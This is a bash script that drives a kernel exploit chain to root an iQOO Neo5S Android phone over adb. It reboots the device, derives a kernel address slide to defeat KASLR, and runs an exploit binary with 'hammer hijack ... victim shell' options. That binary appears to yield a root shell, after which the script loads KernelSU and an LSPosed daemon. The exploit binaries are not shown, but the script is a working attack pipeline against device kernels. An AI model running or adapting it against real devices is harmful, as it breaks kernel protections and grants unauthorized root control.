#!/bin/bash
# 生产版全流程：reboot → 打靶 → fixuts → kernelsu(无探针) → Vector daemon → 软重启 → 自检
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
LOG=run_prod_$(date +%H%M).log
exec > "$LOG" 2>&1
echo "=== PROD full stack start $(date) ==="
"$ADB" reboot
sleep 45
for i in $(seq 1 60); do
  B=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ "$B" = "1" ] && { echo "booted at iter=$i"; break; }
  sleep 3
done
for i in $(seq 1 30); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "load=$L"
  if [ -n "$L" ] && [ "$L" -lt 8 ]; then break; fi
  if [ "$i" -ge 20 ]; then echo "LOAD TIMEOUT, go anyway"; break; fi
  sleep 5
done
"$ADB" push ../ksu-build/kernelsu_prod.ko /data/local/tmp/kernelsu_prod.ko
"$ADB" push ../ksu-build/fixuts_dev.ko /data/local/tmp/fixuts_dev.ko
"$ADB" push post_prod.sh /data/local/tmp/post_prod.sh
"$ADB" push build/kstest /data/local/tmp/kstest
"$ADB" shell 'chmod 755 /data/local/tmp/post_prod.sh /data/local/tmp/kstest; ls -l /data/local/tmp/kernelsu_prod.ko /data/local/tmp/absmod'
"$ADB" push build/perfips /data/local/tmp/perfips
"$ADB" shell 'chmod 755 /data/local/tmp/perfips; rm -f /data/local/tmp/ips.txt; /data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt'
"$ADB" pull /data/local/tmp/ips.txt "$W/ipsprod.txt" 2>&1 | tail -1
SLIDE=$(python "$W/slide_neo5s.py" "$W/ipsprod.txt" 2>&1 | tail -1)
echo "SLIDE_RESULT: $SLIDE"
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
echo "S=$S"
if [ -z "$S" ]; then echo "NO SLIDE, abort"; exit 2; fi
"$ADB" push build/prbin /data/local/tmp/pr
"$ADB" shell "chmod 755 /data/local/tmp/pr; rm -f /data/local/tmp/pr.log; /data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/post_prod.sh"
echo "PR RC=$?"
echo "=== PR TAIL ==="
"$ADB" shell 'tail -20 /data/local/tmp/pr.log' 2>&1
echo "=== POST OUT ==="
"$ADB" shell 'tail -40 /data/local/tmp/post_prod.out 2>&1; cat /data/local/absmod_prod.out 2>&1 | tail -5' 2>&1
echo "=== WAIT SOFT REBOOT ==="
for i in $(seq 1 40); do
  sleep 5
  SS=$("$ADB" shell pidof system_server 2>/dev/null | tr -d '\r')
  LSPD=$("$ADB" shell pidof lspd 2>/dev/null | tr -d '\r')
  echo "iter=$i ss=$SS lspd=$LSPD"
  if [ -n "$SS" ] && [ -n "$LSPD" ] && [ "$i" -ge 12 ]; then break; fi
done
echo "=== FINAL CHECK ==="
"$ADB" shell 'sh /data/local/tmp/chk_final.sh' 2>&1
echo "done $(date)"
